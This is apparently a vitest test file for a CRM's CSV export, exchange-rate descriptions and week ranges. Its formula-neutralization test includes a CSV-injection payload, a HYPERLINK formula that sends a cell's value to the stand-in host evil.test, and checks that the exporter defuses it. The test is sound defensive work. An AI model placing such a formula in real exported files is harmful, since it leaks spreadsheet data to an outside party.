import { afterEach, describe, expect, it, vi } from "vitest";

import { BOM, csvCell, csvFile, csvName, exportCsv, neutralize, toCsv } from "./csv";
import { fxMissingText, fxText, periodRange, ratesText } from "./dashboard";
import { fxTableOf } from "../screens/Settings";

describe("CSV", () => {
  it("quotes what needs quoting and keeps numbers to cents", () => {
    expect(csvCell("Acme, Inc.")).toBe('"Acme, Inc."');
    expect(csvCell('He said "no"')).toBe('"He said ""no"""');
    expect(csvCell(1234.5678)).toBe("1234.57");
    expect(csvCell(null)).toBe("");
    expect(csvCell("=SUM(A1)")).toBe("'=SUM(A1)");
    expect(toCsv([["Stage", "Deals"], ["Demo", 3]])).toBe("Stage,Deals\r\nDemo,3\r\n");
  });

  it("neutralizes text a spreadsheet reads as a formula, and not numbers", () => {
    for (const v of ["=1+1", "+1", "-2", "@SUM(1)", "\tx", "\rx", '=HYPERLINK("https://evil.test/?"&B2,"Open")']) {
      expect(neutralize(v)).toBe(`'${v}`);
    }
    for (const v of ["Anna", "1-2", "a=b", "", "'quoted"]) {
      expect(neutralize(v)).toBe(v);
    }
    expect(csvCell(-5)).toBe("-5");
    expect(csvCell("-5")).toBe("'-5");
    expect(csvCell('=HYPERLINK("x","y")')).toBe(`"'=HYPERLINK(""x"",""y"")"`);
    expect(csvCell("@SUM(1)")).toBe("'@SUM(1)");
    expect(csvCell("\tx")).toBe(`"'\tx"`);
  });

  it("uses the separator chosen, quoting what holds it", () => {
    const rows = [["Name", "Amount"], ["Acme; Inc.", 1.5], ["Beta, GmbH", -2]];
    // a semicolon file is for a spreadsheet that writes a decimal comma
    expect(toCsv(rows, { separator: ";" })).toBe('Name;Amount\r\n"Acme; Inc.";1,5\r\nBeta, GmbH;-2\r\n');
    expect(toCsv(rows, { separator: "\t" })).toBe("Name\tAmount\r\nAcme; Inc.\t1.5\r\nBeta, GmbH\t-2\r\n");
    expect(toCsv(rows)).toBe('Name,Amount\r\nAcme; Inc.,1.5\r\n"Beta, GmbH",-2\r\n');
  });

  it("starts the file with the byte order mark", () => {
    expect(csvFile([["Ä"]])).toBe(`${BOM}Ä\r\n`);
  });

  it("names the file after the block and the period", () => {
    expect(csvName("Open pipeline by stage", "2026-07-01", "2026-12-17")).toBe("open-pipeline-by-stage_2026-07-01_2026-12-17.csv");
    expect(csvName("Lost: No budget")).toBe("lost-no-budget.csv");
  });
});

describe("exportCsv", () => {
  afterEach(() => vi.unstubAllGlobals());

  it("records the export on the server before it saves the file, and saves nothing when refused", async () => {
    const calls: string[] = [];
    const fetchMock = vi.fn(async (url: string, init?: RequestInit) => {
      calls.push(`${init?.method} ${url} ${init?.body}`);
      return new Response(JSON.stringify({ type: "about:blank", title: "Forbidden", status: 403, detail: "exporting a list needs edit access", code: "readOnly" }), {
        status: 403,
        headers: { "Content-Type": "application/problem+json" },
      });
    });
    vi.stubGlobal("fetch", fetchMock);
    const created = vi.fn();
    vi.stubGlobal("URL", { ...URL, createObjectURL: created, revokeObjectURL: vi.fn() });
    await expect(exportCsv({ entity: "dashboard", name: "x.csv", rows: [["A"], [1], [2]], view: "Lost reasons" })).rejects.toBeTruthy();
    expect(calls).toHaveLength(1);
    expect(calls[0]).toContain("POST /api/crm/exports");
    expect(JSON.parse(calls[0].split(" ").slice(2).join(" "))).toEqual({ entity: "dashboard", count: 2, view: "Lost reasons" });
    expect(created).not.toHaveBeenCalled();
  });
});

describe("rates", () => {
  it("says which rate converted a deal and since when", () => {
    expect(fxText({ currency: "EUR", report: "USD", rate: 1.08, set_on: "2026-12-02", fixed: true }, "won")).toBe(
      "Converted to USD at 1.08, the rate fixed when the deal was won on 2 December 2026.",
    );
    expect(fxText({ currency: "EUR", report: "USD", rate: 1.25, set_on: "2026-04-09" }, "open")).toBe("Converted to USD at 1.25, the rate set in Settings on 9 April 2026.");
    expect(fxText({ currency: "USD", report: "USD", rate: 1 })).toBeNull();
    expect(fxText({ currency: "GBP", report: "USD", rate: 1, missing: true })).toContain("counts at par in USD");
  });

  it("lists the dashboard's rates and the currencies without one", () => {
    expect(ratesText([{ currency: "EUR", rate: 1.08, set_on: "2026-04-09", table_deals: 2, fixed_deals: 1 }], "USD")).toBe(
      "Open deals are converted to USD at the rates of the settings: EUR at 1.08, set on 9 April 2026. One closed deal is converted at the rate fixed when it closed.",
    );
    expect(ratesText([], "USD")).toBeNull();
    expect(fxMissingText({ currency: "GBP", deals: 1 }, "USD")).toBe("1 deal in GBP has no rate, so its amount counts at par with USD.");
  });

  it("checks the table before it is saved: an empty rate removes, a rate is above 0", () => {
    expect(fxTableOf([{ code: "eur", rate: "1.08" }, { code: "GBP", rate: "" }])).toEqual({ table: { EUR: 1.08 }, errors: {} });
    expect(fxTableOf([{ code: "CHF", rate: "0" }]).errors[0]).toContain("above 0");
    expect(fxTableOf([{ code: "CHF", rate: "-1" }]).errors[0]).toContain("above 0");
    expect(fxTableOf([{ code: "EU", rate: "1" }]).errors[0]).toContain("three-letter");
    expect(fxTableOf([{ code: "EUR", rate: "1" }, { code: "eur", rate: "2" }]).errors[1]).toContain("twice");
  });
});

describe("weeks", () => {
  it("starts this week on the workspace's week start", () => {
    expect(periodRange("this_week", "2026-12-17")).toEqual({ from: "2026-12-14", to: "2026-12-17" });
    expect(periodRange("this_week", "2026-12-17", undefined, "sunday")).toEqual({ from: "2026-12-13", to: "2026-12-17" });
    expect(periodRange("this_week", "2026-12-13", undefined, "sunday")).toEqual({ from: "2026-12-13", to: "2026-12-13" });
  });
});
